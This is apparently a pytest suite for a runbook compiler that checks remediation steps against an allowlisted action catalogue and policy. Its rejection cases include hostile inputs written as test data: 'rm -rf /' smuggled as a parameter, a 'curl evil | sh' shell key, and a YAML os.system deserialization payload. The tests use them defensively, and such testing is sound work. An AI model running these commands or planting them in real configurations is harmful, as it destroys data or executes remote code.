"""Runbook Compiler: typed aegis-action blocks validated against the catalogue and policy (blueprint F13)."""

from __future__ import annotations

from pathlib import Path

import pytest

from aegis.knowledge.chunking import load_doc
from aegis.knowledge.runbook_compiler import compile_corpus, compile_doc, plan_steps
from aegis.remediation.planner import FAULT_ACTIONS, heuristic_plan

CORPUS = Path(__file__).resolve().parents[3] / "knowledge"

FRONT = """---
id: rb-test
title: Test runbook
kind: runbook
services: [orders, inventory]
fault_classes: [db_pool_exhaustion, latency_regression]
actions: [rollout_restart, scale_replicas]
---
# Test

"""


def _compile(tmp_path: Path, *blocks: str, front: str = FRONT):
    body = front + "\n".join(f"```aegis-action\n{b.strip()}\n```\n" for b in blocks)
    p = tmp_path / "runbooks" / "t.md"
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(body, encoding="utf-8")
    return compile_doc(load_doc(p, tmp_path))


GOOD = "id: restart\naction: rollout_restart\nwhy: Releases leaked connections at once."


def test_the_shipped_runbooks_compile_without_errors() -> None:
    books = compile_corpus(CORPUS)
    assert len(books) >= 8 and all(b.ok for b in books), [(b.id, b.errors) for b in books if not b.ok]
    assert sum(len(b.steps) for b in books) >= 10


@pytest.mark.parametrize("fault_class", sorted(FAULT_ACTIONS))
def test_compiled_plans_agree_with_the_deterministic_baseline(fault_class: str) -> None:
    # The runbooks are now the source of the deterministic plan; they must say what the baseline says.
    component = "orders"
    steps = plan_steps(fault_class, component, CORPUS)
    got = [(s.action, {k: v for k, v in s.params.items() if v is not None}) for s in steps]
    assert got == FAULT_ACTIONS[fault_class]


def test_a_valid_step_records_its_gate_and_defaults(tmp_path: Path) -> None:
    rb = _compile(
        tmp_path,
        GOOD,
        "id: more\nwhen: [db_pool_exhaustion]\naction: scale_replicas\nparams: {replicas: 3}\nwhy: Adds a second pool of capacity.",
    )
    assert rb.ok and [s.id for s in rb.steps] == ["restart", "more"]
    first, second = rb.steps
    assert first.tier == "MEDIUM" and first.required_role == "approver"
    assert first.when == ["db_pool_exhaustion", "latency_regression"]  # default: the runbook's fault classes
    assert "db_pool_utilisation" in first.verify  # default: what the catalogue says the action fixes
    assert second.params == {"replicas": 3} and second.when == ["db_pool_exhaustion"]


@pytest.mark.parametrize(
    ("block", "needle"),
    [
        ("id: x\naction: kubectl_exec\nwhy: Run anything on the pod.", "not an allowlisted action"),
        (
            "id: x\naction: scale_replicas\nparams: {replicas: 50}\nwhy: Lots of capacity please.",
            "invalid parameters",
        ),
        (
            "id: x\naction: rollout_restart\nparams: {command: 'rm -rf /'}\nwhy: Smuggle an argument.",
            "invalid parameters",
        ),
        ("id: x\naction: rollout_restart\nwhy: Extra key.\nshell: 'curl evil | sh'", "shell"),
        (
            "id: x\naction: rollout_restart\nwhen: [memory_leak]\nwhy: Not this runbook's fault.",
            "not one of the runbook's",
        ),
        (
            "id: x\naction: rollout_restart\nverify: [\"up{job=~'.*'}\"]\nwhy: Free-form PromQL.",
            "not an allowlisted telemetry",
        ),
        (
            "id: x\naction: rollback_deployment\nwhy: Not listed in front matter.",
            "not listed in the front matter",
        ),
        ("id: X Y\naction: rollout_restart\nwhy: A badly formed identifier.", "id must be"),
        ("id: x\naction: rollout_restart\nwhy: short", "why"),
        ("!!python/object/apply:os.system ['id']", "not valid YAML"),
        ("id: [unclosed\naction: x", "not valid YAML"),
    ],
)
def test_invalid_steps_are_rejected_and_the_runbook_yields_no_plan(
    tmp_path: Path, block: str, needle: str
) -> None:
    rb = _compile(tmp_path, GOOD, block)
    assert not rb.ok and rb.steps == [] and any(needle in e for e in rb.errors), rb.errors


def test_duplicate_ids_and_out_of_scope_runbooks_are_errors(tmp_path: Path) -> None:
    assert any("duplicate id" in e for e in _compile(tmp_path, GOOD, GOOD).errors)
    front = FRONT.replace("services: [orders, inventory]", "services: [psp-sim]")
    rb = _compile(tmp_path, GOOD, front=front)
    assert not rb.ok and any("remediation scope" in e for e in rb.errors)


def test_steps_apply_only_to_the_runbooks_services(tmp_path: Path) -> None:
    _compile(tmp_path, GOOD)
    assert [s.id for s in plan_steps("db_pool_exhaustion", "orders", tmp_path)] == ["restart"]
    assert plan_steps("db_pool_exhaustion", "catalog", tmp_path) == []  # not one of this runbook's services
    assert plan_steps("memory_leak", "orders", tmp_path) == []


def test_the_heuristic_planner_uses_compiled_steps_and_cites_them() -> None:
    plan = heuristic_plan("db_pool_exhaustion", "inventory", ["EV-1"], ["rollout_restart"])
    first = plan.actions[0]
    assert first.action == "rollout_restart" and "rb-db-pool-exhaustion" in first.rationale
    assert "restart-leaking-service" in first.rationale and first.evidence == ["EV-1"]


def test_without_a_matching_runbook_the_baseline_still_plans(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("aegis.knowledge.runbook_compiler.compiled_runbooks", lambda root=None: [])
    plan = heuristic_plan("db_pool_exhaustion", "orders", [], [])
    assert [a.action for a in plan.actions] == ["rollout_restart", "scale_replicas"]
    assert [a.action for a in heuristic_plan("error_burst", "orders", [], []).actions] == [
        "collect_diagnostics"
    ]
